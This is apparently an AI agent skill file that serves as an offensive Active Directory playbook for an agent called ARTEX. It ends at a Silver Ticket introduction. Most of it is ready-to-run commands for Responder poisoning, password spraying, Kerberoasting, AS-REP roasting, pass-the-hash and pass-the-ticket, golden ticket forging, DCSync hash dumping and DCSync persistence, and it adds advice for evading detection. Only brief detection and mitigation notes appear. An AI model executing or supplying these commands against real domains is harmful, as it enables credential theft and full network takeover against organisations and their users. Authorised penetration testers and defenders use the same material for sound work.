---
name: active-directory-attacks
description: Active Directory attack methodology — BloodHound enumeration, Kerberoasting, AS-REP Roast, Pass-the-Hash/Ticket, Golden/Silver Ticket, DCSync, ACL abuse, password spraying, and AD lateral movement techniques.
trigger: active directory, ad attacks, bloodhound, kerberoast, kerberoasting, asreproast, pass the hash, pass the ticket, golden ticket, silver ticket, dcsync, ldap enumeration, ad enumeration, sharphound, impacket, mimikatz, ad lateral movement, ad privilege escalation, password spraying ad, laps, acl abuse, ntlm relay, responder, rubeus
---

# Active Directory Attack Methodology

Comprehensive production reference for AD offensive operations: enumeration, credential attacks, Kerberos abuse, lateral movement, domain persistence, and forest escalation. All commands are sourced from HackTricks AD Methodology.

> **OPSEC note:** Kerberos requires FQDN — IP-based access falls back to NTLM. Always sync clocks with `ntpdate <DC_IP>` before Kerberos operations to avoid KRB_AP_ERR_SKEW.

## Environment fit — what runs from ARTEX's container vs. a reached Windows host

ARTEX's container is Debian Linux. The Linux-side commands throughout this file run directly:
the full **Impacket** suite (`secretsdump.py`, `GetUserSPNs.py`, `GetNPUsers.py`, `psexec.py`,
`wmiexec.py`, `ticketer.py`, `ticket_converter.py`, `rbcd.py`, `getST.py`, `getTGT.py`) is
confirmed installed, as are `hashcat`/`john`/`hydra`/`ncrack`. `kerbrute` and `bloodyAD` are not
pre-baked but are realistically fetchable at runtime (`kerbrute` is a static Go binary off GitHub
releases; `bloodyAD` is `pip install bloodyad`). **NetExec/CrackMapExec (`nxc`/`crackmapexec`,
used throughout this file for SMB/LDAP enumeration) is not pre-installed** — it's PyPI-installable
(`pipx install netexec`) but needs a C compiler for the `arc4` dependency and Rust for `aardwolf`;
verify build tooling is actually present before planning around it mid-engagement, and fall back
to the equivalent Impacket tools (`samrdump.py`, `lookupsid.py`, `rpcdump.py`) where it isn't.

Everything PowerShell-only — **Mimikatz, Rubeus, PowerView, SharpHound, Invoke-Mimikatz,
EnableAllTokenPrivs**, and anything invoked with `Invoke-Mimikatz -Command` — requires an
already-compromised **Windows** host with a shell; it does not run inside ARTEX's own container.
**BloodHound CE's own web/Neo4j stack** (the `docker compose` deployment shown under Phase 2) is
likewise not something to stand up inside ARTEX's container (no Docker-in-Docker configured
here) — collect graph data instead with `RustHound-CE` or NetExec's `--bloodhound` LDAP collection
(both Linux-native) and point the output at a BloodHound CE instance that lives outside this
container.

## Handoff

This file assumes a target network/domain is already reachable and often assumes some initial
foothold or credential. For what comes before and after:

- **`nmap-scanning`** / **`network-services-pentesting`** — host and SMB/LDAP/Kerberos/MSSQL
  service discovery that typically precedes everything in this file.
- **`windows-privesc`** / **`linux-privesc`** — once a specific host is compromised (via PtH, a
  relayed ticket, Kerberoast-derived creds, etc.), local privilege escalation on that box.

---

## Phase 0 — AD Structure Reference

| Layer | Description |
|-------|-------------|
| Forest | Top-level security boundary; multiple trees linked by trusts |
| Tree | Group of domains sharing a common root |
| Domain | Container for users, computers, groups, and policies |
| OU | Organizational unit — GPO and delegation target |
| Object | User, computer, group, shared folder, printer |

Key AD services: Domain Services (auth/directory), Certificate Services (PKI/ADCS), DNS, Federation Services (SSO), Rights Management.

---

## Phase 1 — Recon Without Credentials

### Network scanning and DNS enumeration

```bash
# Subdomain discovery
gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt

# LDAP enumeration (anonymous)
nmap -n -sV --script "ldap* and not brute" -p 389 <DC_IP>

# SMB null session check
enum4linux -a -u "" -p "" <DC_IP>
smbmap -u "" -p "" -P 445 -H <DC_IP>
smbclient -U '%' -L //<DC_IP>

# Guest session
enum4linux -a -u "guest" -p "" <DC_IP>
smbmap -u "guest" -p "" -P 445 -H <DC_IP>
```

### Subnet discovery with NetExec

```bash
# Discover hosts, SMB signing, null auth
netexec smb 10.2.10.0/24

# Generate /etc/hosts entries automatically
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

Hosts showing `(signing:False)` are relay-prone. DCs with SMB signing required but LDAP signing disabled remain viable relay-to-LDAP targets.

### User enumeration without credentials

```bash
# Kerbrute — valid users return TGT or PREAUTH_REQUIRED; invalid return PRINCIPAL_UNKNOWN
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt

# Nmap Kerberos enum
nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

# Metasploit
msf> use auxiliary/gather/kerberos_enumusers

# CrackMapExec null session user dump
crackmapexec smb domain.es -u '' -p '' --users | awk '{print $4}' | uniq

# MS-NRPC no-auth enumeration (DsrGetDcNameEx2)
python3 nauth.py -t target -u users_file.txt
```

### OWA / Outlook Web Access enumeration

```powershell
Import-Module .\MailSniper.ps1
Invoke-DomainHarvestOWA -ExchHostname [ip]
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

### Common AD username conventions

`firstname.lastname`, `f.lastname`, `firstlast`, `flastname`, `lastname.f` — use namemash.py to generate candidates from full names.

### LLMNR/NBT-NS poisoning (Responder)

```bash
# Poison LLMNR/NBT-NS/mDNS to capture NTLMv2 challenge hashes
responder -I eth0 -wrf

# Crack captured NetNTLMv2
hashcat -m 5600 captured_hashes.txt wordlist.txt
```

---

## Phase 2 — BloodHound / AD Enumeration (With Credentials)

### BloodHound Community Edition deployment

```bash
# Docker CE (recommended)
curl -L https://ghst.ly/getbhce | docker compose -f - up
# Web UI: http://localhost:8080
```

### SharpHound collection (Windows)

```powershell
# Full collection (noisy)
SharpHound.exe --CollectionMethods All

# Targeted / lower noise
SharpHound.exe --CollectionMethods Group,LocalAdmin,Session,Trusts,ACL

# Stealth LDAP only
SharpHound.exe --Stealth --LDAP

# Loop for session data
SharpHound.exe --CollectionMethods Session --Loop --Loopduration 03:09:41

# From non-domain-joined host
runas /netonly /user:CORP\svc_bh cmd.exe
SharpHound.exe -d corp.local --CollectionMethods Group,LocalAdmin,Session,Trusts,ACL
```

### Cross-platform collection (Linux/macOS)

```bash
# RustHound-CE — CE-compatible output
rusthound-ce -d corp.local -u svc.collector@corp.local -p 'Passw0rd!' -z

# NetExec LDAP-driven BloodHound dump
nxc ldap dc01.corp.local -u svc.collector -p 'Passw0rd!' --bloodhound --collection All
```

### Key BloodHound queries for attack planning

- **Kerberoastable Users** — surfaces SPN accounts, check pwdLastSet and allowed etypes
- **Shortest Paths to Domain Admins** — prioritize attack chains
- **Find Principals with DCSync Rights** — immediate escalation targets
- **Computers where DA has sessions** — PTT/PTH pivot targets
- **ACL Paths to Domain Admin** — WriteDACL, GenericAll, GenericWrite edges

### PowerView enumeration (authenticated)

```powershell
# All domain users
Get-DomainUser
Get-DomainUser * -SPN          # Kerberoastable
Get-DomainUser -PreauthNotRequired  # AS-REP roastable

# Groups and membership
Get-DomainGroup
Get-DomainGroupMember "Domain Admins"

# Computers
Get-DomainComputer
Get-DomainComputer -Unconstrained   # Unconstrained delegation hosts

# ACL abuse candidates
Get-ObjectAcl -ResolveGUIDs | Where-Object {$_.ActiveDirectoryRights -match "GenericAll|WriteDACL|WriteOwner"}

# GPO info
Get-DomainGPO
Get-DomainPolicy

# Trust enumeration
Get-DomainTrust
```

### Other enumeration tools

| Tool | Purpose |
|------|---------|
| ADRecon | Comprehensive Excel report (ACLs, GPOs, trusts, CA templates) |
| PingCastle | Health check with risk scoring |
| Group3r | GPO misconfiguration finder |
| AD Explorer (Sysinternals) | GUI directory browser and snapshot comparison |
| adPEAS | Automated AD privilege escalation checks |
| ADSearch | LDAP-driven search |

```powershell
# ADRecon
.\ADRecon.ps1 -OutputDir C:\Temp\ADRecon

# PingCastle
PingCastle.exe --healthcheck --server corp.local --user bob --password "P@ssw0rd!"

# Group3r
Group3r.exe -f gpo.log
```

### LDAP search for credentials in user attributes

```bash
ldapsearch -h <DC_IP> -x -b "DC=domain,DC=local" -s sub "*" | grep -i password
ldapsearch -h <DC_IP> -x -b "DC=domain,DC=local" "(userPassword=*)" userPassword
```

---

## Phase 3 — Password Spraying

> Always retrieve the password policy before spraying to avoid lockouts.

### Get password policy

```bash
# Linux
crackmapexec <IP> -u 'user' -p 'password' --pass-pol
enum4linux -u 'username' -p 'password' -P <IP>
rpcclient -U "" -N <DC_IP> -c querydominfo
ldapsearch -h <DC_IP> -x -b "DC=DOMAIN,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength

# Windows
net accounts
(Get-DomainPolicy)."SystemAccess"
```

### Spray from Linux

```bash
# CrackMapExec — SMB spray
crackmapexec smb <IP> -u users.txt -p passwords.txt

# NetExec — targeted, low-noise
netexec smb <DC_FQDN> -u users.txt -p 'Password123!' --continue-on-success --no-bruteforce --shares

# Kerbrute — Kerberos pre-auth spray (generates 4768/4771 instead of 4625)
./kerbrute_linux_amd64 passwordspray -d lab.ropnop.com --dc 10.10.10.10 domain_users.txt Password123
./kerbrute_linux_amd64 bruteuser -d lab.ropnop.com --dc 10.10.10.10 passwords.lst targetuser

# Spray with lockout-aware delay
spray.sh -smb <targetIP> <usernameList> <passwordList> <AttemptsPerLockoutPeriod> <LockoutPeriodInMinutes> <DOMAIN>

# rpcclient loop
for u in $(cat users.txt); do
    rpcclient -U "$u%Welcome1" -c "getusername;quit" <DC_IP> | grep Authority;
done
```

### Spray from Windows

```powershell
# Rubeus brute
.\Rubeus.exe brute /users:users.txt /passwords:passwords.txt /domain:<domain> /outfile:hits.txt
.\Rubeus.exe brute /passwords:passwords.txt /outfile:hits.txt

# Invoke-DomainPasswordSpray (auto-reads policy, limits attempts)
Invoke-DomainPasswordSpray -UserList .\users.txt -Password 123456 -Verbose
```

### "Must change password at next logon" exploitation

```bash
# RID brute to build user list
netexec smb <dc_fqdn> -u '' -p '' --rid-brute | awk -F'\\\\| ' '/SidTypeUser/ {print $3}' > users.txt

# Spray empty password — STATUS_PASSWORD_MUST_CHANGE = free account takeover
netexec smb <DC_FQDN> -u users.txt -p '' --continue-on-success

# Change password without knowing old one (SAMR)
env NEWPASS='P@ssw0rd!2025#'
netexec smb <DC_FQDN> -u <User> -p '' -M change-password -o NEWPASS="$NEWPASS"

# Validate
netexec smb <DC_FQDN> -u <User> -p "$NEWPASS" --pass-pol
```

### PSO-aware / Kerberos pre-auth spraying (SpearSpray)

```bash
# Basic run
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local

# Target specific OU
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -q "(&(objectCategory=person)(objectClass=user)(department=IT))"

# Stealth: 5 threads, jitter 3-5s, max 10 RPS, leave 2 attempts before lockout
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -t 5 -j 3,5 --max-rps 10 -thr 2

# Tag hits in BloodHound Neo4j
spearspray -u pentester -p Password123 -d fabrikam.local -dc dc01.fabrikam.local \
  -nu neo4j -np bloodhound --uri bolt://localhost:7687
```

### OWA / Exchange spraying

```bash
# Ruler
./ruler-linux64 --domain reel2.htb -k brute --users users.txt --passwords passwords.txt --delay 0 --verbose

# MSF modules
msf> use auxiliary/scanner/http/owa_login
msf> use auxiliary/scanner/http/owa_ews_login
```

### Microsoft 365 / Entra ID spraying

```bash
# TREVORspray
trevorspray --recon corp.com
trevorspray -u users.txt -p 'Winter2025!' \
  --url https://login.windows.net/<tenant-id>/oauth2/token \
  --delay 5 --jitter 3 --lockout-delay 60

# Spray365 (resumable execution plan)
python3 spray365.py generate normal -ep plan.s365 -d corp.com \
  -u users.txt -pf passwords.txt --delay 30 -mD 1800 -S -rUA
python3 spray365.py spray -ep plan.s365 -l 5

# o365spray
o365spray --validate --domain corp.com
o365spray --enum -U users.txt --domain corp.com --enum-module onedrive
o365spray --spray -U valid.txt -P passwords.txt --count 1 --lockout 15 --domain corp.com
```

> **Entra Smart Lockout:** Repeating the same bad password does not increment the counter; new candidates do. Familiar/unfamiliar locations use separate counters. Spray one password per round.

---

## Phase 4 — Kerberoasting

### How it works

Any authenticated domain user can request a TGS for any SPN-bearing account. The TGS is encrypted with the service account's password-derived key and can be cracked offline. No elevated privileges needed.

| Etype | Hashcat Mode | Speed (RTX 5090) | Notes |
|-------|-------------|-----------------|-------|
| RC4-HMAC (etype 23) | 13100 | ~4.18 billion/s | Unsalted NT hash; downgrade when possible |
| AES128 (etype 17) | 19600 | ~6.8 million/s | PBKDF2 salted |
| AES256 (etype 18) | 19700 | ~6.8 million/s | PBKDF2 salted |

### Enumerate SPN accounts

```powershell
# Windows — setspn built-in
setspn.exe -Q */*      # Focus on user accounts (not computer$ accounts)

# PowerView
Get-NetUser -SPN | Select-Object serviceprincipalname

# Rubeus stats (etype coverage, password age)
.\Rubeus.exe kerberoast /stats
```

```bash
# Linux — NetExec LDAP
netexec ldap <DC_FQDN> -u <USER> -p <PASS> --kerberoast kerberoast.hashes

# Impacket
GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USER> -outputfile hashes.kerberoast
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER> -outputfile hashes.kerberoast
GetUserSPNs.py -request-user <samAccountName> -dc-ip <DC_IP> <DOMAIN>/<USER>

# With NT hash
GetUserSPNs.py -request -dc-ip <DC_IP> -hashes <LMHASH>:<NTHASH> <DOMAIN>/<USER> -outputfile hashes.kerberoast
```

### Request and dump TGS tickets (Windows)

```powershell
# Technique 1 — .NET request + Mimikatz export
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/mgmt.domain.local"
klist
Invoke-Mimikatz -Command '"kerberos::list /export"'

# Technique 2 — Rubeus (preferred)
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast                    # All SPNs
.\Rubeus.exe kerberoast /user:svc_mssql /outfile:hashes.kerberoast   # Single account
.\Rubeus.exe kerberoast /ldapfilter:'(admincount=1)' /nowrap          # Admins only
.\Rubeus.exe kerberoast /rc4opsec /outfile:hashes.rc4                 # RC4 downgrade via tgtdeleg
.\Rubeus.exe kerberoast /aes /outfile:hashes.aes                      # AES-only accounts

# PowerView — all user SPNs to CSV
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\kerberoast.csv -NoTypeInformation
```

### Crack

```bash
# John
john --format=krb5tgs --wordlist=wordlist.txt hashes.kerberoast

# Hashcat
hashcat -m 13100 -a 0 hashes.rc4 wordlist.txt        # RC4 etype 23
hashcat -m 19600 -a 0 hashes.aes128 wordlist.txt     # AES128 etype 17
hashcat -m 19700 -a 0 hashes.aes256 wordlist.txt     # AES256 etype 18
```

### Targeted Kerberoast (GenericWrite / GenericAll over a user)

When BloodHound shows GenericWrite or GenericAll over a user with no existing SPN:

```powershell
# Windows
Set-DomainObject -Identity <targetUser> -Set @{serviceprincipalname='fake/TempSvc-rand'} -Verbose
.\Rubeus.exe kerberoast /user:<targetUser> /nowrap /rc4
Set-DomainObject -Identity <targetUser> -Clear serviceprincipalname -Verbose
```

```bash
# Linux — automates add SPN -> request -> remove
targetedKerberoast.py -d '<DOMAIN>' -u <WRITER_SAM> -p '<WRITER_PASS>'
hashcat <outfile>.hash /path/to/rockyou.txt
```

### Kerberoast without credentials (AS-requested STs)

If a no-preauth user exists, craft a KRB_AS_REQ requesting a service ticket instead of a TGT:

```bash
# Impacket
GetUserSPNs.py -no-preauth "NO_PREAUTH_USER" -usersfile users.txt -dc-host dc.domain.local domain.local/

# Rubeus
Rubeus.exe kerberoast /outfile:kerberoastables.txt /domain:domain.local /dc:dc.domain.local /nopreauth:NO_PREAUTH_USER /spn:TARGET_SERVICE
```

### Detection — Event ID 4769

```powershell
Get-WinEvent -FilterHashtable @{Logname='Security'; ID=4769} -MaxEvents 1000 |
  Where-Object {
    ($_.Message -notmatch 'krbtgt') -and
    ($_.Message -notmatch '\$$') -and
    ($_.Message -match 'Failure Code:\s+0x0') -and
    ($_.Message -match 'Ticket Encryption Type:\s+(0x17|0x12|0x11)') -and
    ($_.Message -notmatch '\$@')
  } |
  Select-Object -ExpandProperty Message
```

### Mitigation

- Use **gMSA/dMSA** — 120+ char random passwords, auto-rotating, cracking impractical
- Set `msDS-SupportedEncryptionTypes` to AES-only (decimal 24) and rotate password
- Remove unnecessary SPNs from user accounts
- Use 25+ character random passwords where managed accounts aren't feasible

---

## Phase 5 — AS-REP Roasting (ASREPRoast)

### How it works

Users with `DONT_REQ_PREAUTH` set (UAC flag 4194304) return an AS_REP encrypted with their password-derived key without requiring any authentication first. Can be requested with or without valid credentials.

### Enumerate vulnerable users

```powershell
# PowerView
Get-DomainUser -PreauthNotRequired -verbose
```

```bash
# bloodyAD
bloodyAD -u user -p 'password' -d domain.lab --host <DC_IP> get search \
  --filter '(&(userAccountControl:1.2.840.113556.1.4.803:=4194304)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))' \
  --attr sAMAccountName
```

### Request AS_REP hashes

```bash
# Linux — Impacket (no creds needed if you have a username list)
impacket-GetNPUsers -no-pass -usersfile usernames.txt -dc-ip <dc_ip> <domain>/ -format hashcat -outputfile hashes.asreproast

# With domain creds (LDAP-enum roastable users automatically)
impacket-GetNPUsers <domain>/<user>:<pass> -request -format hashcat -outputfile hashes.asreproast

# NetExec — no creds
netexec ldap <dc> -u users.txt -p '' --asreproast out.asreproast

# NetExec — with creds (LDAP query)
netexec ldap <dc> -u <user> -p '<pass>' --asreproast out.asreproast

# Kerbrute user enumeration + roast pipeline
kerbrute userenum users.txt -d domain --dc dc.domain
```

```powershell
# Windows — Rubeus
.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast
.\Rubeus.exe asreproast /user:username /format:hashcat /outfile:hashes.asreproast
.\Rubeus.exe asreproast /aes   # Request AES etypes
```

### Crack

```bash
# Hash format: $krb5asrep$23$ = RC4 (etype 23), $krb5asrep$17/$18$ = AES
john --format=krb5asrep --wordlist=passwords_kerb.txt hashes.asreproast
hashcat -m 18200 -a 0 hashes.asreproast passwords_kerb.txt   # RC4 / etype 23
```

### ASREPRoast without credentials (MITM)

```bash
# ASRepCatcher — MITM position forces RC4 downgrade
ASRepCatcher relay -dc $DC_IP

# Passive listening only (no packet alteration)
ASRepCatcher listen
```

### Force DONT_REQ_PREAUTH on a controlled account

```powershell
# Toggle via PowerView (GenericAll/GenericWrite required)
Set-DomainObject -Identity <username> -XOR @{useraccountcontrol=4194304} -Verbose
```

```bash
# bloodyAD
bloodyAD -u user -p 'password' -d domain.lab --host <DC_IP> add uac -f DONT_REQ_PREAUTH 'target_user'
# Cleanup
bloodyAD -u user -p 'password' -d domain.lab --host <DC_IP> remove uac -f DONT_REQ_PREAUTH 'target_user'
```

---

## Phase 6 — Pass the Hash (PtH)

Once an NT hash is obtained (LSASS dump, SAM, DCSync, secretsdump), use it for authentication without knowing the plaintext password.

```bash
# CrackMapExec / NetExec
crackmapexec smb <IP> -u administrator -H <NT_HASH> --local-auth
netexec smb <DC_IP> -u administrator -H <NT_HASH>

# Impacket PsExec / WMIExec
psexec.py -hashes :<NT_HASH> <DOMAIN>/<USER>@<IP>
wmiexec.py -hashes :<NT_HASH> <DOMAIN>/<USER>@<IP>
smbexec.py -hashes :<NT_HASH> <DOMAIN>/<USER>@<IP>

# Local admin spray (--local-auth = 1 attempt per machine)
crackmapexec smb --local-auth 10.10.10.0/24 -u administrator -H <NT_HASH> | grep "+"
```

### Over-Pass-the-Hash / Pass-the-Key

Use an NT hash to request a Kerberos TGT. Useful when NTLM is disabled and only Kerberos is allowed.

```powershell
# Mimikatz
Invoke-Mimikatz -Command '"sekurlsa::pth /user:Administrator /ntlm:<NT_HASH> /domain:<DOMAIN>"'

# Rubeus — request TGT using NT hash
.\Rubeus.exe asktgt /user:Administrator /rc4:<NT_HASH> /domain:<DOMAIN> /ptt

# Impacket
getTGT.py -hashes :<NT_HASH> <DOMAIN>/<USER>
export KRB5CCNAME=<USER>.ccache
psexec.py <DOMAIN>/<USER>@<IP> -k -no-pass
```

---

## Phase 7 — Pass the Ticket (PTT)

Steal a Kerberos ticket (TGT or TGS) and inject it to impersonate the ticket's owner.

### Harvest tickets

```powershell
# List current session tickets
.\Rubeus.exe triage

# Dump by LUID
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))

# Mimikatz — export all tickets
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

### Inject and use tickets

```powershell
# Windows — Mimikatz
mimikatz.exe "kerberos::ptt [0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi"

# Windows — Rubeus
.\Rubeus.exe ptt /ticket:[0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi

# Verify
klist

# Use with PsExec
.\PsExec.exe -accepteula \\lab-wdc01.jurassic.park cmd
```

```bash
# Linux — Impacket (ccache format)
export KRB5CCNAME=/root/impacket-examples/krb5cc_1120601113_ZFxZpK
python psexec.py jurassic.park/trex@labwws02.jurassic.park -k -no-pass
```

### Ticket format conversion (Linux <-> Windows)

```bash
# ccache (Linux) <-> kirbi (Windows)
python ticket_converter.py velociraptor.ccache velociraptor.kirbi
python ticket_converter.py velociraptor.kirbi velociraptor.ccache
```

---

## Phase 8 — Golden Ticket

### How it works

Forge a TGT signed by the `krbtgt` account's NTLM hash (or AES key). A valid Golden Ticket grants access to any service as any user in the domain, indefinitely — until `krbtgt` is reset **twice**.

### Prerequisites

- `krbtgt` NTLM hash or AES keys (requires DA/DCSync)
- Domain SID
- Target username (real or synthetic)

### Acquire krbtgt hash

```bash
# DCSync (preferred — see Phase 9)
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Mimikatz on DC
Invoke-Mimikatz -Command '"lsadump::dcsync /user:krbtgt"'
```

### Forge and inject Golden Ticket

```bash
# Linux — Impacket ticketer
python ticketer.py -nthash <KRBTGT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> <USERNAME>
export KRB5CCNAME=/root/impacket-examples/<USERNAME>.ccache
python psexec.py <DOMAIN>/<USERNAME>@<DC_FQDN> -k -no-pass

# AES key (preferred — less detectable)
python3 ticketer.py -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 -extra-pac administrator
```

```powershell
# Windows — Rubeus (with LDAP for realistic PAC)
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<domain> /sid:<domain_sid> /user:Administrator /ptt /ldap /nowrap /printcmd

# AES256 (preferred)
.\Rubeus.exe golden /aes256:<krbtgt_aes256> /domain:<domain> /sid:<domain_sid> /user:Administrator /ptt /ldap /nowrap

# Mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:<SID> /krbtgt:<HASH> /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt

# AES256 key
kerberos::golden /user:Administrator /domain:<DOMAIN> /sid:<SID> /aes256:<AES256_KEY> /ticket:golden.kirbi
```

### OPSEC: Avoid detection

- Use **AES keys** — RC4 (`0x17`) tickets in AES-only domains are easy to spot
- Set realistic ticket lifetime (`/endin:600 /renewmax:10080` = 10h, 7d) — default 10-year Mimikatz TGTs are flagged
- Use `/ldap` in Rubeus to pull real user/group metadata for the PAC
- No 4768 before a 4769 = forged TGT (detectors look for this correlation)
- Double-reset `krbtgt` to invalidate all outstanding Golden Tickets

### Detection events

- **4769** without a preceding **4768** = forged TGT
- **4672** Admin logon with unusual accounts
- RC4 usage in AES-hardened domains on `krbtgt`

---

## Phase 9 — DCSync

### How it works

DCSync simulates a Domain Controller replication request (MS-DRSR / DRSUAPI) to pull password hashes without touching LSASS or NTDS.dit on disk. Any account with these three rights on the domain naming context can perform it:

- `DS-Replication-Get-Changes`
- `DS-Replication-Get-Changes-All`
- `DS-Replication-Get-Changes-In-Filtered-Set` (for RODC-filtered attributes)

Default holders: **Domain Admins, Enterprise Admins, Administrators, Domain Controllers**.

### Enumerate who has DCSync rights

```powershell
# PowerView — all principals with replication rights
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs |
  ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}

# Filter out default groups — find unexpected trustees
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### DCSync locally (Mimikatz on DC)

```powershell
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\Administrator"'
```

### DCSync remotely (Impacket secretsdump)

```bash
# Full domain dump
secretsdump.py <user>:<password>@<DC_IP> -outputfile dcsync_hashes

# Only NTLM material (faster)
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only krbtgt
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Privileged accounts only (adminCount=1)
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Include metadata and password history for reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

`-just-dc` produces three output files: NTLM hashes, Kerberos keys, and cleartext passwords for accounts with reversible encryption enabled.

### DCSync using a captured DC machine TGT

```bash
# Generate krb5.conf
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# NetExec using cached TGT
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Impacket with Kerberos ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

### Grant DCSync rights (persistence)

```powershell
# PowerView — grant DCSync to any user
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName <username> -Rights DCSync -Verbose

# Alternative
Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity <username> -Rights DCSync
```

```bash
# bloodyAD (Linux)
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

### Detection

- **Event ID 4662** — Operation on an object (audit policy must be enabled)
- **Event ID 5136** — Directory service object modified
- **Event ID 4670** — Permissions on an object changed
- Tool: [AD ACL Scanner](https://github.com/canix1/ADACLScanner) for ACL baseline/comparison
- Detect: Multiple `GetNCChanges` calls from a non-DC IP address

---

## Phase 10 — Hash Shucking (NT Candidate Attacks)

Use existing NT hashes as password candidates for other slower formats (Kerberos RC4, NetNTLM, DCC/DCC2) without needing to know the plaintext. Effective after any domain compromise with a large NT hash corpus.

### Build NT hash corpus

```bash
# DCSync with history (up to 24 previous hashes per account)
secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt

# Local SAM/LSA dump
nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa > lsa_dump.txt
```

### NT-candidate Hashcat modes

| Hash Type | Regular Mode | NT-Candidate Mode |
|-----------|-------------|-------------------|
| DCC (Domain Cached Credentials) | 1100 | 31500 |
| DCC2 | 2100 | 31600 |
| NetNTLMv1 / NetNTLMv1+ESS | 5500 | 27000 |
| NetNTLMv2 | 5600 | 27100 |
| Kerberos etype 23 TGS-REP (Kerberoast) | 13100 | 35300 |
| Kerberos etype 23 AS-REP (ASREPRoast) | 18200 | 35400 |

> NT-candidate inputs must be raw 32-hex NT hashes. Disable rule engines — mangling corrupts key material. Does NOT work against AES etypes (17/18).

### Example: Kerberoast RC4 shucking (mode 35300)

```bash
# 1. Capture RC4 TGS
GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS

# 2. Shuck with NT candidate list
hashcat -m 35300 roastable_TGS nt_candidates.txt

# 3. Immediately pivot via PtH on match
nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
```

### Example: DCC2 shucking (mode 31600)

```bash
# Dump cached logons from compromised workstation
nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt

# Shuck DCC2 with NT candidates
hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt

# Hit = PtH opportunity
nxc smb <dc_ip> -u highpriv -H <hash>
```

---

## Phase 11 — Silver Ticket

### How it works

Forge a TGS for a **specific service** using the NTLM hash of the service account (or computer account `$`). No communication with the DC is needed to create or use the ticket. Limited to the specific service/host — does not provide domain-wide access.

